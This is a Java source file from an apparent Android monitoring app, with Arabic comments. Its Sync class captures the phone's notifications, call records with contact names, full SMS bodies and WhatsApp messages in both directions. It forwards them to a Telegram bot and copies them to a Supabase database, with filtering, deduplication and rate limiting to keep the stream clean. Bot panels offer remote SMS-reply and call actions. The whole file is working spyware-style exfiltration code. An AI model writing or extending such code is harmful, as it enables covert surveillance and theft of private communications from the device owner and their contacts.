package com.hakim.eila;

import android.content.Context;
import android.content.SharedPreferences;
import android.provider.CallLog;

import java.text.SimpleDateFormat;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Date;
import java.util.HashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.Map;

import org.json.JSONObject;

/**
 * Sync — مزامنة البيانات مع البوت.
 *
 * ✅ V5.5 — التحسينات:
 *  - 🆕 pushToSupabase: تسجيل في DiagLog
 *  - 🆕 callTypeToDirection: توحيد المنطق
 *  - 🆕 metadata إضافية
 *  - كل الوظائف السابقة كما هي
 */
public class Sync {

    private static final Object DLOCK = new Object();
    private static final Object PLOCK = new Object();
    private static final Object CLOCK = new Object();
    private static final Object RLOCK = new Object();

    private static final ArrayDeque<String> RECENT = new ArrayDeque<String>();
    private static final int RECENT_MAX = 200;

    private static final Map<String, Long> TIMED_CACHE = new HashMap<String, Long>();
    private static final int TIMED_CACHE_MAX = 500;
    private static volatile long lastTimedFlush = 0L;
    private static final long TIMED_FLUSH_INTERVAL = 30_000L;

    private static final String DUP_PREF = "hakim_dup";
    private static final int DUP_MAX = 400;

    private static final long KW_WIN = 10_000L;
    private static final long SUMMARY_WIN = 60_000L;
    private static final String SUMMARY_PREF = "hakim_notif_summary";
    private static final long SMS_WIN = 5 * 60 * 1000L;
    private static final long CALL_WIN = 2 * 60 * 1000L;
    private static final long WA_WIN = 30_000L;
    private static final long NOTIF_WIN = 30_000L;

    private static final String[] SUMMARY_PKGS = {
        "com.whatsapp", "com.whatsapp.w4b", "org.telegram.messenger",
        "com.facebook.orca", "com.google.android.apps.messaging",
        "com.samsung.android.messaging"
    };

    private static final int LOCAL_RATE_MAX = 25;
    private static final long LOCAL_RATE_WIN = 60_000L;
    private static final ArrayDeque<Long> localSends = new ArrayDeque<Long>();

    private static volatile long statTotalReceived = 0L;
    private static volatile long statFiltered = 0L;
    private static volatile long statSent = 0L;
    private static volatile long statRateDelayed = 0L;

    private static final Map<String, String> CONTACTS_CACHE = new HashMap<String, String>();
    private static final int CONTACTS_CACHE_MAX = 500;

    /* ══════════════════════════════════════════════
     * Helpers
     * ══════════════════════════════════════════════ */

    public static String esc(String s) {
        if (s == null) return "";
        StringBuilder b = new StringBuilder();
        for (int i = 0; i < s.length(); i++) {
            char ch = s.charAt(i);
            if (ch == '&') b.append("&amp;");
            else if (ch == '<') b.append("&lt;");
            else if (ch == '>') b.append("&gt;");
            else b.append(ch);
        }
        return b.toString();
    }

    public static String json(String s) {
        if (s == null) return "";
        StringBuilder o = new StringBuilder();
        for (int i = 0; i < s.length(); i++) {
            char ch = s.charAt(i);
            if (ch == '"' || ch == '\\') o.append('\\').append(ch);
            else if (ch == '\n') o.append("\\n");
            else if (ch == '\r') o.append("\\r");
            else if (ch == '\t') o.append("\\t");
            else if (ch < 0x20) o.append(' ');
            else o.append(ch);
        }
        return o.toString();
    }

    private static String cleanInvisible(String s) {
        if (s == null) return "";
        return KeywordLogTextUtils.cleanInvisible(s);
    }

    private static String deviceHeader(Context c) {
        try {
            String d = DeviceIdentity.display(c), s = DeviceIdentity.shortId(c);
            if (d == null || d.isEmpty()) d = "جهاز";
            if (s == null || s.isEmpty()) s = "?";
            return "📱 <b>" + esc(d) + "</b> [<code>" + esc(s) + "</code>]";
        } catch (Exception e) { return "📱 جهاز"; }
    }

    private static String deviceHeaderMini(Context c) {
        try {
            String s = DeviceIdentity.shortId(c);
            if (s == null || s.isEmpty()) s = "?";
            return "📱 <code>" + esc(s) + "</code>";
        } catch (Exception e) { return "📱 ?"; }
    }

    private static String deviceName(Context c) {
        try {
            String d = DeviceIdentity.display(c);
            return (d == null || d.isEmpty()) ? "جهاز" : d;
        } catch (Exception e) { return "جهاز"; }
    }

    private static String prettyCached(Context c, String number) {
        if (number == null || number.trim().isEmpty()) return "رقم غير معروف";
        String key = number.trim();
        synchronized (CLOCK) {
            String cached = CONTACTS_CACHE.get(key);
            if (cached != null) return cached;
        }
        String pretty = Contacts.pretty(c, key);
        synchronized (CLOCK) {
            if (CONTACTS_CACHE.size() > CONTACTS_CACHE_MAX) {
                Iterator<Map.Entry<String, String>> it = CONTACTS_CACHE.entrySet().iterator();
                int toRemove = CONTACTS_CACHE.size() - CONTACTS_CACHE_MAX / 2;
                for (int i = 0; i < toRemove && it.hasNext(); i++) {
                    it.next();
                    it.remove();
                }
            }
            CONTACTS_CACHE.put(key, pretty);
        }
        return pretty;
    }

    /* ══════════════════════════════════════════════
     * Dedup helpers
     * ══════════════════════════════════════════════ */

    private static SharedPreferences dupPrefs(Context c) {
        return c.getApplicationContext().getSharedPreferences(DUP_PREF, Context.MODE_PRIVATE);
    }

    private static boolean dup(Context c, String hash) {
        if (hash == null) return false;
        synchronized (DLOCK) {
            if (RECENT.contains(hash)) return true;
            if (c != null) {
                try {
                    SharedPreferences p = dupPrefs(c);
                    String key = "d" + Integer.toHexString(hash.hashCode());
                    if (p.getBoolean(key, false)) {
                        RECENT.addLast(hash);
                        trimRecent();
                        return true;
                    }
                    p.edit().putBoolean(key, true).apply();
                    if (p.getAll().size() > DUP_MAX) {
                        cleanupDupPrefs(c, p);
                    }
                } catch (Throwable ignored) {}
            }
            RECENT.addLast(hash);
            trimRecent();
            return false;
        }
    }

    private static void cleanupDupPrefs(Context c, SharedPreferences p) {
        try {
            Map<String, ?> all = p.getAll();
            List<String> keysToRemove = new ArrayList<String>();
            int toRemove = all.size() - DUP_MAX / 2;
            for (String key : all.keySet()) {
                if (toRemove <= 0) break;
                if (key.startsWith("d")) {
                    keysToRemove.add(key);
                    toRemove--;
                }
            }
            SharedPreferences.Editor ed = p.edit();
            for (String key : keysToRemove) ed.remove(key);
            ed.apply();
        } catch (Exception ignored) {}
    }

    private static boolean dupTimed(Context c, String hash, long windowMs) {
        if (hash == null || c == null) return false;
        long now = System.currentTimeMillis();
        synchronized (DLOCK) {
            Long last = TIMED_CACHE.get(hash);
            if (last != null && (now - last) < windowMs) return true;
            TIMED_CACHE.put(hash, now);

            if (TIMED_CACHE.size() > TIMED_CACHE_MAX) {
                long cutoff = now - 600_000L;
                Iterator<Map.Entry<String, Long>> it = TIMED_CACHE.entrySet().iterator();
                while (it.hasNext()) {
                    if (it.next().getValue() < cutoff) it.remove();
                }
            }

            if (now - lastTimedFlush > TIMED_FLUSH_INTERVAL) {
                flushTimedCache(c);
            }
        }
        return false;
    }

    public static void flushTimedCache(Context c) {
        if (c == null) return;
        synchronized (DLOCK) {
            try {
                SharedPreferences p = dupPrefs(c);
                SharedPreferences.Editor ed = p.edit();
                for (Map.Entry<String, Long> e : TIMED_CACHE.entrySet()) {
                    ed.putLong("t" + Integer.toHexString(e.getKey().hashCode()), e.getValue());
                }
                ed.apply();
                lastTimedFlush = System.currentTimeMillis();
            } catch (Exception ignored) {}
        }
    }

    private static void trimRecent() {
        while (RECENT.size() > RECENT_MAX) RECENT.removeFirst();
    }

    private static String ts(long t) {
        long time = t <= 0 ? System.currentTimeMillis() : t;
        return new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date(time));
    }

    private static boolean localRateAllowed() {
        synchronized (RLOCK) {
            long now = System.currentTimeMillis();
            while (!localSends.isEmpty() && (now - localSends.peekFirst()) > LOCAL_RATE_WIN) {
                localSends.pollFirst();
            }
            if (localSends.size() >= LOCAL_RATE_MAX) {
                statRateDelayed++;
                return false;
            }
            localSends.addLast(now);
            return true;
        }
    }

    public static String stats(Context c) {
        try {
            return "📊 <b>إحصائيات Sync</b>\n\n"
                + "📥 إجمالي المستقبَل: <b>" + statTotalReceived + "</b>\n"
                + "🚫 مُفلتر: <b>" + statFiltered + "</b>\n"
                + "✅ مُرسل للبوت: <b>" + statSent + "</b>\n"
                + "⏸️ متأخر (Rate): <b>" + statRateDelayed + "</b>\n"
                + "💾 Cache تكرار: <b>" + TIMED_CACHE.size() + "</b>\n"
                + "📇 Cache جهات اتصال: <b>" + CONTACTS_CACHE.size() + "</b>";
        } catch (Exception e) { return "❌ فشل"; }
    }

    /* ══════════════════════════════════════════════
     * Noise detection
     * ══════════════════════════════════════════════ */

    private static boolean isNoiseNotification(String appName, String title, String text) {
        statTotalReceived++;
        String t = cleanInvisible(title), x = cleanInvisible(text);
        String a = appName == null ? "" : appName.trim();
        if (t.isEmpty() && x.isEmpty()) { statFiltered++; return true; }
        if (!t.isEmpty() && !a.isEmpty()) {
            String tL = t.toLowerCase(Locale.US), aL = a.toLowerCase(Locale.US);
            boolean sameName = tL.equals(aL) || tL.equals("whatsapp") || tL.equals("واتساب")
                || tL.equals("whatsapp business") || tL.equals("telegram") || tL.equals("تيليجرام")
                || tL.equals("messenger") || tL.equals("messages") || tL.equals("الرسائل")
                || tL.equals("server") || tL.equals("خدمة");
            if (sameName && isSummaryText(x)) { statFiltered++; return true; }
        }
        if (isSummaryText(x)) { statFiltered++; return true; }
        if (isSystemNotificationText(x)) { statFiltered++; return true; }
        if (x.matches(".*(من|from)\\s+\\d+\\s*(دردشة|دردشات|chat|chats).*")) { statFiltered++; return true; }
        return false;
    }

    private static boolean isSummaryText(String x) {
        if (x == null || x.isEmpty()) return true;
        String l = x.toLowerCase(Locale.US).trim();
        if (l.contains("جارٍ التحقق") || l.contains("جاري التحقق") || l.contains("التحقق من")
            || l.contains("جار التحقق") || l.contains("جارٍ الفحص") || l.contains("جاري الفحص")
            || l.contains("checking") || l.contains("verifying") || l.contains("syncing") || l.contains("مزامنة")) return true;
        if (l.startsWith("جارٍ ") || l.startsWith("جاري ") || l.startsWith("جار ")
            || l.startsWith("checking ") || l.startsWith("loading ") || l.startsWith("syncing ")) return true;
        if (l.matches(".*\\d+\\s*(رسالة|رسائل).*(من|from).*\\d+.*(دردشة|دردشات|chat|chats).*")) return true;
        if (l.matches(".*\\d+\\s*(message|messages).*(from).*\\d+.*(chat|chats).*")) return true;
        if (l.matches("^\\d+\\s*(رسالة|رسائل|message|messages)\\s*(جديدة|جديد|new)?\\s*$")) return true;
        if (l.matches("^\\d+\\s*(دردشة|دردشات|chat|chats)\\s*(جديدة|جديد|new)?\\s*$")) return true;
        if (l.matches("^\\d+\\s*(رسالة|رسائل|message|messages)\\s*$")) return true;
        if (l.contains("رسائل جديدة") && l.length() < 40 && !l.contains(":")) return true;
        return false;
    }

    private static boolean isSystemNotificationText(String x) {
        if (x == null || x.isEmpty()) return false;
        String l = x.toLowerCase(Locale.US);
        if (x.length() > 200) return false;

        String[] battery = {
            "طاقة البطارية", "البطارية منخفضة", "البطارية ممتلئة", "شحن البطارية",
            "شاحن", "يشحن", "وضع توفير الطاقة", "توفير الطاقة", "توفير شحن",
            "استهلاك البطارية", "battery", "charging", "battery low", "low battery",
            "battery saver", "power save", "power saving", "battery full", "battery level",
            "بطارية ضعيفة", "بطارية منخفضة", "مستوى البطارية", "نسبة البطارية",
            "الشحن", "قيد الشحن", "جاري الشحن", "اكتمل الشحن", "أوقف الشحن",
            "بطء الشحن", "شحن سريع", "charge your", "connect charger"
        };
        for (String p : battery) if (l.contains(p.toLowerCase(Locale.US))) return true;

        String[] net = {
            "wi-fi", "wifi", "wi fi", "شبكة", "بيانات الجوال", "بيانات الهاتف",
            "الإنترنت", "انترنت", "بلوتوث", "bluetooth", "nfc", "شبكة الجوال",
            "mobile data", "cellular", "hotspot", "نقطة الاتصال", "الطيران",
            "وضع الطيران", "airplane", "aeroplane", "signal", "الإشارة",
            "لا توجد خدمة", "شبكة ضعيفة", "connected to", "متصل بـ", "غير متصل"
        };
        for (String p : net) if (l.contains(p.toLowerCase(Locale.US)) && x.length() < 80) return true;

        String[] sys = {
            "جارٍ التحقق", "جاري التحقق", "التحقق من رسائل", "جارٍ الفحص", "جاري الفحص",
            "فحص رسائل", "جارٍ التحميل", "جاري التحميل", "جارٍ الإرسال", "جاري الإرسال",
            "جارٍ المزامنة", "جاري المزامنة", "جارٍ التحضير", "جاري التحضير",
            "جارٍ التثبيت", "جاري التثبيت", "جارٍ التحديث", "جاري التحديث",
            "checking for", "checking messages", "loading", "syncing", "verifying"
        };
        for (String p : sys) if (l.contains(p.toLowerCase(Locale.US)) && x.length() < 80) return true;

        String[] updates = {
            "update available", "تحديث متوفر", "تحديث جديد متوفر", "تحديث النظام",
            "system update", "تحديث الأمان", "security update", "تحديث التطبيقات",
            "app updates", "play store", "متجر بلاي", "تحديث تطبيقات", "تحديثات التطبيقات"
        };
        for (String p : updates) if (l.contains(p.toLowerCase(Locale.US))) return true;

        String[] heat = {
            "الجهاز ساخن", "درجة حرارة", "حرارة عالية", "device hot", "temperature",
            "overheating", "حرارة الجهاز", "تبريد الجهاز", "cooling down"
        };
        for (String p : heat) if (l.contains(p.toLowerCase(Locale.US))) return true;

        String[] storage = {
            "مساحة التخزين", "storage full", "ذاكرة ممتلئة", "مساحة ممتلئة",
            "storage", "ذاكرة", "usb", "مشغل الوسائط", "media",
            "مساحة منخفضة", "low storage", "نفدت المساحة"
        };
        for (String p : storage) if (l.contains(p.toLowerCase(Locale.US)) && x.length() < 100) return true;

        String[] alarm = {
            "منبه", "alarm", "timer", "مؤقت", "ساعة الإيقاف", "stopwatch",
            "event soon", "حدث قريب", "calendar", "تقويم", "موعد",
            "reminder", "تذكير"
        };
        for (String p : alarm) if (l.contains(p.toLowerCase(Locale.US)) && x.length() < 80) return true;

        String[] media = {
            "playing music", "playing media", "now playing", "موسيقى",
            "media session", "يدير الموسيقى", "spotify", "youtube music",
            "music", "أغنية", "song"
        };
        for (String p : media) if (l.contains(p.toLowerCase(Locale.US)) && x.length() < 60) return true;

        String[] sync = {
            "syncing contacts", "syncing calendar", "backup", "نسخ احتياطي",
            "backup complete", "اكتمل النسخ", "مزامنة جهات الاتصال",
            "مزامنة التقويم", "google photos backup"
        };
        for (String p : sync) if (l.contains(p.toLowerCase(Locale.US))) return true;

        String[] ui = {
            "واجهة مستخدم النظام", "system ui", "قيود الخلفية", "background restriction",
            "التطبيق يعمل في الخلفية", "استخدام البيانات", "data usage",
            "استخدام البطارية", "battery usage", "screen recording", "تسجيل الشاشة",
            "screenshot", "لقطة شاشة", "silent notification", "إشعار صامت"
        };
        for (String p : ui) if (l.contains(p.toLowerCase(Locale.US))) return true;

        String[] mode = {
            "الوضع الليلي", "night mode", "dark mode", "الوضع الصامت", "silent mode",
            "do not disturb", "لا تقاطع", "عدم الإزعاج", "وضع الطيران", "airplane mode"
        };
        for (String p : mode) if (l.contains(p.toLowerCase(Locale.US)) && x.length() < 60) return true;

        return false;
    }

    private static boolean isSummaryPackage(String pkg) {
        if (pkg == null) return false;
        for (String p : SUMMARY_PKGS) if (p.equals(pkg)) return true;
        return false;
    }

    private static boolean isRepeatedSummary(Context c, String pkg, String text) {
        if (c == null || pkg == null) return false;
        if (!isSummaryPackage(pkg)) return false;
        if (!isSummaryText(cleanInvisible(text))) return false;
        try {
            SharedPreferences sp = c.getApplicationContext().getSharedPreferences(SUMMARY_PREF, Context.MODE_PRIVATE);
            String key = "s_" + Integer.toHexString(pkg.hashCode());
            long last = sp.getLong(key, 0L);
            long now = System.currentTimeMillis();
            if (last > 0 && (now - last) < SUMMARY_WIN) return true;
            sp.edit().putLong(key, now).apply();
        } catch (Throwable ignored) {}
        return false;
    }

    /* ══════════════════════════════════════════════
     * ✅ V5.5: pushToSupabase — مع DiagLog
     * ══════════════════════════════════════════════ */

    private static void pushToSupabase(final Context c,
									   final String type,
									   final String direction,
									   final String source,
									   final String content) {
        pushToSupabase(c, type, direction, source, content, null);
    }

    private static void pushToSupabase(final Context c,
									   final String type,
									   final String direction,
									   final String source,
									   final String content,
									   final JSONObject extraMeta) {
        if (c == null) return;
        new Thread(new Runnable() {
				public void run() {
					try {
						JSONObject meta = extraMeta;
						if (meta == null) meta = new JSONObject();

						try {
							meta.put("device_id", DeviceIdentity.shortId(c));
							meta.put("device_display", DeviceIdentity.display(c));
							meta.put("timestamp", System.currentTimeMillis());
						} catch (Exception ignored) {}

						boolean ok = SupabaseClient.pushMessage(c, type, direction, source, content, meta);

						/* ✅ V5.5: تسجيل في DiagLog */
						try {
							if (ok) {
								DiagLog.add(c, "sync", "✅ pushed " + type + " → Supabase");
							} else {
								DiagLog.add(c, "error", "❌ فشل push " + type + " → Supabase");
							}
						} catch (Exception ignored) {}

					} catch (Exception e) {
						try {
							DiagLog.add(c, "error", "❌ sync push: " + e.getMessage());
						} catch (Exception ignored) {}
					}
				}
			}, "sync-push").start();
    }

    /* ══════════════════════════════════════════════
     * الإشعارات
     * ══════════════════════════════════════════════ */

    public static void notification(Context c, String pkg, String appName, String title, String text, long time) {
        if (!new Store(c).ready()) return;

        if (NotifFilter.isIgnored(c, pkg)) { statFiltered++; return; }
        if (NotifFilter.isMuted(c, pkg)) { statFiltered++; return; }

        if (isNoiseNotification(appName, title, text)) return;
        if (isRepeatedSummary(c, pkg, text)) return;
        if (dupTimed(c, "notif|" + pkg + "|" + title + "|" + text, NOTIF_WIN)) { statFiltered++; return; }
        if (!localRateAllowed()) return;

        StringBuilder sb = new StringBuilder();
        sb.append("🔔 <b>إشعار جديد</b>\n");
        sb.append(deviceHeaderMini(c)).append("\n");
        sb.append("🕘 ").append(ts(time)).append("\n\n");
        sb.append("<b>").append(esc(appName)).append("</b>");
        if (title != null && !title.trim().isEmpty()) sb.append("\n").append(esc(title.trim()));
        if (text != null && !text.trim().isEmpty()) sb.append("\n").append(esc(text.trim()));

        statSent++;
        Telegram.sendWithKeyboard(c, sb.toString(), BotKeyboardV2.notificationPanel(pkg));
    }

    /* ══════════════════════════════════════════════
     * المكالمات — للتوافق
     * ══════════════════════════════════════════════ */

    public static void callWithTime(Context c, String number, boolean incoming,
                                    long durationMs, long startTime) {
        int type = incoming
            ? (durationMs <= 0 ? CallLog.Calls.MISSED_TYPE : CallLog.Calls.INCOMING_TYPE)
            : CallLog.Calls.OUTGOING_TYPE;
        callWithType(c, number, type, durationMs, startTime);
    }

    public static void call(Context c, String number, boolean incoming, long durationMs) {
        callWithTime(c, number, incoming, durationMs, System.currentTimeMillis() - durationMs);
    }

    public static void missedCall(Context c, String number, long time) {
        callWithType(c, number, CallLog.Calls.MISSED_TYPE, 0L, time);
    }

    /* ══════════════════════════════════════════════
     * ✅ V5.5: callTypeToDirection
     * ══════════════════════════════════════════════ */

    private static String callTypeToDirection(int callType) {
        switch (callType) {
            case CallLog.Calls.OUTGOING_TYPE: return "out";
            case CallLog.Calls.INCOMING_TYPE: return "in";
            case CallLog.Calls.MISSED_TYPE: return "missed";
            case CallLog.Calls.REJECTED_TYPE: return "rejected";
            case CallLog.Calls.BLOCKED_TYPE: return "blocked";
            case CallLog.Calls.VOICEMAIL_TYPE: return "voicemail";
            default: return "in";
        }
    }

    /* ══════════════════════════════════════════════
     * callWithType — النسخة الكاملة
     * ══════════════════════════════════════════════ */

    public static void callWithType(Context c, String number, int callType,
                                    long durationMs, long startTime) {
        if (!new Store(c).ready()) return;
        statTotalReceived++;

        String kind;
        switch (callType) {
            case CallLog.Calls.INCOMING_TYPE:
                kind = "📥 مكالمة واردة";
                break;
            case CallLog.Calls.OUTGOING_TYPE:
                kind = "📤 مكالمة صادرة";
                break;
            case CallLog.Calls.MISSED_TYPE:
                kind = "❌ مكالمة فائتة";
                break;
            case CallLog.Calls.REJECTED_TYPE:
                kind = "🚫 مكالمة مرفوضة";
                break;
            case CallLog.Calls.BLOCKED_TYPE:
                kind = "⛔ مكالمة محظورة";
                break;
            case CallLog.Calls.VOICEMAIL_TYPE:
                kind = "📩 رسالة صوتية";
                break;
            default:
                kind = "📞 مكالمة";
                break;
        }

        String num = (number == null || number.trim().isEmpty()) ? "رقم غير معروف" : number.trim();

        String callKey = "call|" + callType + "|" + num;

        if (dupTimed(c, callKey, CALL_WIN)) {
            statFiltered++; return;
        }
        if (!localRateAllowed()) return;

        long sec = durationMs / 1000;
        String dur = String.format(Locale.US, "%d:%02d", sec / 60, sec % 60);

        StringBuilder sb = new StringBuilder();
        sb.append(kind).append("\n");
        sb.append(deviceHeader(c)).append("\n");
        sb.append("🕘 ").append(ts(startTime > 0 ? startTime : System.currentTimeMillis())).append("\n");
        sb.append("📞 ").append(esc(prettyCached(c, num))).append("\n");
        if (durationMs > 0) {
            sb.append("⏱️ المدة: ").append(dur);
        }

        statSent++;
        Telegram.sendWithKeyboard(c, sb.toString(), BotKeyboardV2.callActionsPanel(num));

        /* ✅ V5.5: نسخة إلى Supabase مع metadata */
        try {
            String direction = callTypeToDirection(callType);
            String content = kind;
            if (durationMs > 0) content += " — المدة: " + dur;

            JSONObject meta = new JSONObject();
            meta.put("call_type", callType);
            meta.put("duration_ms", durationMs);
            meta.put("start_time", startTime);

            pushToSupabase(c, "call", direction, num, content, meta);
        } catch (Exception ignored) {}
    }
	/* ══════════════════════════════════════════════
     * SMS — كل الرسائل بنفس الأزرار (مع Supabase)
     * ══════════════════════════════════════════════ */

    public static void sms(Context c, String number, String body, boolean outgoing, long time) {
        if (!new Store(c).ready()) return;
        if (body == null || body.trim().isEmpty()) return;
        statTotalReceived++;
        String num = number == null ? "" : number.trim();
        if (dupTimed(c, "sms|" + outgoing + "|" + num + "|" + body.trim(), SMS_WIN)) {
            statFiltered++; return;
        }
        if (!localRateAllowed()) return;

        StringBuilder sb = new StringBuilder();
        String myDevice = deviceName(c);
        if (outgoing) {
            sb.append("📤 <b>رسالة مرسلة</b>\n");
            sb.append("📱 من: <b>").append(esc(myDevice)).append("</b>\n");
            sb.append("📞 إلى: ").append(esc(prettyCached(c, num))).append("\n");
            sb.append("🕘 ").append(ts(time)).append("\n\n");
            sb.append(esc(body));
        } else {
            sb.append("📥 <b>رسالة مستلمة</b>\n");
            sb.append("📞 من: ").append(esc(prettyCached(c, num))).append("\n");
            sb.append("📱 إلى: <b>").append(esc(myDevice)).append("</b>\n");
            sb.append("🕘 ").append(ts(time)).append("\n\n");
            sb.append(esc(body));
        }

        statSent++;

        if (num != null && !num.isEmpty()) {
            Telegram.sendWithKeyboard(c, sb.toString(), BotKeyboardV2.smsReplyPanel(num));
        } else {
            Telegram.sendWithKeyboard(c, sb.toString(), BotKeyboardV2.compact());
        }

        /* ✅ V5.5: نسخة إلى Supabase مع metadata */
        try {
            JSONObject meta = new JSONObject();
            meta.put("body_length", body == null ? 0 : body.length());
            meta.put("has_contact", !Contacts.pretty(c, num).equals(num));

            pushToSupabase(c, "sms",
						   outgoing ? "out" : "in",
						   num,
						   body == null ? "" : body,
						   meta);
        } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * الكلمات المفتاحية
     * ══════════════════════════════════════════════ */

    public static void keyword(Context c, String app, String kind, String text) {
        if (!new Store(c).ready()) return;
        if (text == null || text.trim().isEmpty()) return;
        statTotalReceived++;
        String body = text.trim();
        if (dupTimed(c, "kw|" + app + "|" + body, KW_WIN)) { statFiltered++; return; }
        if (!localRateAllowed()) return;

        StringBuilder sb = new StringBuilder();
        sb.append("🔎 <b>").append(esc(kind)).append("</b>\n");
        sb.append(deviceHeader(c)).append("\n");
        sb.append("🕘 ").append(ts(System.currentTimeMillis())).append("\n");
        sb.append("🧩 التطبيق: ").append(esc(app)).append("\n\n");
        sb.append(esc(body));

        statSent++;
        Telegram.send(c, sb.toString());
    }

    /* ══════════════════════════════════════════════
     * WhatsApp (مع Supabase)
     * ══════════════════════════════════════════════ */

    public static void whatsapp(Context c, String chat, String body, boolean outgoing, long time) {
        if (!new Store(c).ready()) return;
        if (body == null || body.trim().isEmpty()) return;
        statTotalReceived++;
        String ch = chat == null ? "" : chat.trim();
        if (dupTimed(c, "wa|" + outgoing + "|" + ch + "|" + body.trim(), WA_WIN)) {
            statFiltered++; return;
        }
        if (!localRateAllowed()) return;

        StringBuilder sb = new StringBuilder();
        sb.append(outgoing ? "📤 <b>واتساب — صادرة</b>" : "💬 <b>واتساب — واردة</b>").append("\n");
        sb.append(deviceHeader(c)).append("\n");
        sb.append("🕘 ").append(ts(time)).append("\n");
        sb.append("👤 ").append(esc(ch.isEmpty() ? "غير معروف" : ch)).append("\n\n");
        sb.append(esc(body));

        statSent++;
        Telegram.send(c, sb.toString());

        /* ✅ V5.5: نسخة إلى Supabase */
        try {
            pushToSupabase(c, "wa",
						   outgoing ? "out" : "in",
						   ch.isEmpty() ? "غير معروف" : ch,
						   body == null ? "" : body);
        } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * مساعدات الإرسال
     * ══════════════════════════════════════════════ */

    public static void plain(Context c, String text) {
        if (text == null) return;
        if (hasHtmlTags(text)) Telegram.send(c, text);
        else Telegram.send(c, esc(text));
    }

    public static void plainForce(Context c, String text) {
        if (text == null) return;
        if (hasHtmlTags(text)) Telegram.sendForce(c, text);
        else Telegram.sendForce(c, esc(text));
    }

    public static void html(Context c, String html) {
        if (html == null || html.isEmpty()) return;
        Telegram.send(c, html);
    }

    public static void htmlForce(Context c, String html) {
        if (html == null || html.isEmpty()) return;
        Telegram.sendForce(c, html);
    }

    private static boolean hasHtmlTags(String text) {
        if (text == null) return false;
        return text.contains("<b>") || text.contains("</b>")
            || text.contains("<i>") || text.contains("</i>")
            || text.contains("<u>") || text.contains("</u>")
            || text.contains("<s>") || text.contains("</s>")
            || text.contains("<code>") || text.contains("</code>")
            || text.contains("<pre>") || text.contains("</pre>")
            || text.contains("<a ");
    }

    public static void withDevice(Context c, String html) {
        String full = deviceHeader(c) + "\n\n" + (html == null ? "" : html);
        Telegram.send(c, full);
    }

    public static void withDeviceKeyboard(Context c, String html, org.json.JSONObject markup) {
        String full = deviceHeader(c) + "\n\n" + (html == null ? "" : html);
        Telegram.sendWithKeyboard(c, full, markup);
    }
}
